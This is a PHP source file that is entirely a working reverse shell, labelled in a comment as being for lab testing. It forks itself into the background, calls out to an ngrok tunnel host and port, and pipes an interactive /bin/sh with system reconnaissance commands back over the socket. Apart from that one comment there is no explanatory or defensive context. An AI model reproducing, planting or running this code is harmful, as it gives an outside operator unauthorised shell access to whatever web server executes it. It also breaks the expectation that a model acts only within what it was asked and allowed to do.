<?php
// PHP Reverse Shell for Lab Testing
// Target: 5.tcp.eu.ngrok.io:16128

// 1. Configuration
$ip = '5.tcp.eu.ngrok.io';  // The Ngrok forwarding URL
$port = 16128;              // The Ngrok forwarding Port

// 2. Buffer Size
$chunk_size = 1400;
$write_a = null;
$error_a = null;
$shell = 'uname -a; w; id; /bin/sh -i'; // Command to execute

// 3. Daemonize (prevent the web request from hanging)
if (function_exists('pcntl_fork')) {
    $pid = pcntl_fork();
    if ($pid == -1) {
        die("could not fork");
    } else if ($pid) {
        exit(); // Parent exits
    }
    // Child becomes session leader
    if (posix_setsid() == -1) {
        die("could not detach from terminal");
    }
}

// 4. Open Socket Connection
$sock = fsockopen($ip, $port, $errno, $errstr, 30);
if (!$sock) {
    echo "$errstr ($errno)";
    exit(1);
}

// 5. Spawn Shell Process
$descriptorspec = array(
   0 => array("pipe", "r"),  // stdin is a pipe that the child will read from
   1 => array("pipe", "w"),  // stdout is a pipe that the child will write to
   2 => array("pipe", "w")   // stderr is a pipe that the child will write to
);

$process = proc_open($shell, $descriptorspec, $pipes);

if (is_resource($process)) {
    // Unblock streams
    stream_set_blocking($pipes[0], 0);
    stream_set_blocking($pipes[1], 0);
    stream_set_blocking($pipes[2], 0);
    stream_set_blocking($sock, 0);

    echo "Successfully connected to $ip:$port";

    while (1) {
        // Check for end of connection
        if (feof($sock)) {
            echo "Connection terminated";
            break;
        }
        if (feof($pipes[1])) {
            echo "Shell process terminated";
            break;
        }

        // Wait for data
        $read_a = array($sock, $pipes[1], $pipes[2]);
        $num_changed_sockets = stream_select($read_a, $write_a, $error_a, null);

        // Read from socket -> Write to Shell STDIN
        if (in_array($sock, $read_a)) {
            $input = fread($sock, $chunk_size);
            fwrite($pipes[0], $input);
        }

        // Read from Shell STDOUT -> Write to socket
        if (in_array($pipes[1], $read_a)) {
            $input = fread($pipes[1], $chunk_size);
            fwrite($sock, $input);
        }

        // Read from Shell STDERR -> Write to socket
        if (in_array($pipes[2], $read_a)) {
            $input = fread($pipes[2], $chunk_size);
            fwrite($sock, $input);
        }
    }

    fclose($sock);
    fclose($pipes[0]);
    fclose($pipes[1]);
    fclose($pipes[2]);
    proc_close($process);
} else {
    echo "Could not spawn shell process";
}
?>
